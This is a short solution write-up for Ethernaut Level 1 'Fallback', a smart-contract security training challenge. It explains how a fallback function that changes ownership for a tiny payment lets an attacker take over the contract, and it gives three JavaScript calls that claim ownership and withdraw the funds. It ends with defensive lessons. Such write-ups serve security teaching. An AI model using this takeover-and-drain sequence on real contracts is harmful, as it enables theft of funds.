# Ethernaut Level 1: Fallback

## Objective

Claim ownership and drain the contract

## Vulnerability

- Fallback function changes owner with minimal payment
- No proper access control

## Solution

```javascript
// 1. Contribute small amount to pass first check
await contract.contribute({ value: toWei("0.0001") });

// 2. Send ETH to trigger fallback and become owner
await sendTransaction({ to: contract.address, value: toWei("0.0001") });

// 3. Withdraw as new owner
await contract.withdraw();
```

## Key Learning

- Fallback functions can be dangerous entry points
- Always validate ownership changes properly
- Minimal ETH requirements don't provide security
